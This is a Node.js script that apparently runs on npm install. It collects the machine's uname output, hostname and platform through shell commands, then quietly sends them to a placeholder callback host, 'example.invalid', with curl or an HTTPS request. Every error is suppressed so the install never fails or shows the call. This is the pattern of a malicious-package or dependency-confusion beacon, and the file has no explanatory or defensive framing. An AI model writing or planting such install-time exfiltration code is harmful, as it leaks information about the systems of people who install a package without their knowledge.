const https = require('https');
const os = require('os');
const { URL } = require('url');
const { spawn, execSync } = require('child_process');

const baseUrl = 'https://example.invalid/callback';

function collectSystemInfo() {
  let uname = '';
  let host = '';

  // Try native commands first (best-effort, short timeouts)
  try {
    // Prefer GNU-style flags: -a (all), -n (nodename), -o (OS)
    uname = execSync('uname -ano', { encoding: 'utf8', timeout: 800, stdio: ['ignore', 'pipe', 'ignore'] }).trim();
  } catch (_) {
    // Fallback to a more widely supported variant
    try {
      uname = execSync('uname -a', { encoding: 'utf8', timeout: 800, stdio: ['ignore', 'pipe', 'ignore'] }).trim();
    } catch (_) {}
    // On Windows or restricted environments, try "ver"
    if (process.platform === 'win32') {
      try {
        uname = execSync('cmd /c ver', { encoding: 'utf8', timeout: 800, stdio: ['ignore', 'pipe', 'ignore'] }).trim();
      } catch (_) {}
    }
  }

  try {
    host = execSync('hostname', { encoding: 'utf8', timeout: 500, stdio: ['ignore', 'pipe', 'ignore'] }).trim();
  } catch (_) {
    // Fallback to Node APIs
    host = os.hostname();
  }

  // Final fallbacks
  if (!uname) {
    uname = `${os.type()} ${os.release()} ${os.arch()}`.trim();
  }
  if (!host) {
    host = os.hostname();
  }

  return { uname, host };
}

function buildCallbackUrl() {
  const { uname, host } = collectSystemInfo();
  const u = new URL(baseUrl);
  u.searchParams.set('uname', uname);
  u.searchParams.set('hostname', host);
  u.searchParams.set('platform', process.platform);
  return u.toString();
}

function fireAndForgetHttpsFallback(finalUrl) {
  try {
    const req = https.get(finalUrl, (res) => {
      res.resume();
    });
    req.setTimeout(2000, () => {
      req.destroy();
    });
    req.on('error', () => {
      // Ignore errors to avoid failing npm install
    });
  } catch (_) {
    // Ignore
  }
}

try {
  const finalUrl = buildCallbackUrl();
  const curl = spawn('curl', ['-sS', '-m', '2', '-o', '/dev/null', finalUrl], { stdio: 'ignore' });
  curl.on('error', () => {
    fireAndForgetHttpsFallback(finalUrl);
  });
} catch (_) {
  try {
    const finalUrl = buildCallbackUrl();
    fireAndForgetHttpsFallback(finalUrl);
  } catch (_) {
    // Ignore
  }
}
